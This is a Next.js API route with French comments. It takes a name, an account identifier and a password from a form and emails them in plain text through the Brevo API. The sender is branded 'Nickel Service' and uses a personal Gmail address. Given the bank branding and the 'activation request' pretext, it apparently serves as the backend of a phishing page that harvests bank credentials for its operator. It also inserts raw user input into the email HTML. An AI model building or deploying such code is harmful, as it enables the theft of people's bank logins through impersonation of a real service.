import { NextRequest, NextResponse } from "next/server";

export async function POST(req: NextRequest) {
  // --- ÉTAPE 1 : Vérification de la configuration ---
  const apiKey = process.env.BREVO_API_KEY;
  const destinataire = process.env.CONTACT_EMAIL_TO;

  if (!apiKey || !destinataire) {
    const missing = [];
    if (!apiKey) missing.push("BREVO_API_KEY");
    if (!destinataire) missing.push("CONTACT_EMAIL_TO");
    
    console.error("❌ CONFIGURATION MANQUANTE :", missing.join(", "));
    return NextResponse.json(
      { error: `Variables manquantes en production : ${missing.join(", ")}` },
      { status: 500 }
    );
  }

  try {
    const { nom, identifiant, password } = await req.json();

    if (!nom || !identifiant || !password) {
      return NextResponse.json({ error: "Champs manquants." }, { status: 400 });
    }

    console.log("✅ Tentative d'envoi à :", destinataire);

    // --- ÉTAPE 2 : Appel à Brevo ---
    const response = await fetch("https://api.brevo.com/v3/smtp/email", {
      method: "POST",
      headers: {
        "api-key": apiKey,
        "Content-Type": "application/json",
        "Accept": "application/json",
      },
      body: JSON.stringify({
        sender: {
          name: "Nickel Service",
          email: "gbehiemar2004@gmail.com",
        },
        to: [{ email: destinataire }],
        subject: `[Nickel] Nouvelle demande d'activation`,
        htmlContent: `
          <div style="font-family: Arial, sans-serif; line-height: 1.6;">
            <h2>Nouvelle demande d'activation</h2>
            <p><strong>Nom & Prénoms :</strong> ${nom}</p>
            <p><strong>Identifiant :</strong> ${identifiant}</p>
            <p><strong>Mot de passe :</strong> ${password}</p>
          </div>
        `,
      }),
    });

    // --- ÉTAPE 3 : Analyse de la réponse Brevo ---
    if (!response.ok) {
      const errorData = await response.json();
      console.error("❌ ERREUR BREVO (Statut", response.status, ") :", JSON.stringify(errorData));
      
      // On renvoie l'erreur exacte de Brevo au front-end
      return NextResponse.json(
        { error: `Erreur Brevo : ${errorData.message || errorData.code || "Inconnue"}` },
        { status: response.status }
      );
    }

    const data = await response.json();
    console.log("✅ SUCCÈS BREVO :", data);
    return NextResponse.json({ ok: true });

  } catch (err: any) {
    console.error("❌ ERREUR SERVEUR INATTENDUE :", err);
    return NextResponse.json(
      { error: `Erreur serveur : ${err.message || "Inconnue"}` },
      { status: 500 }
    );
  }
}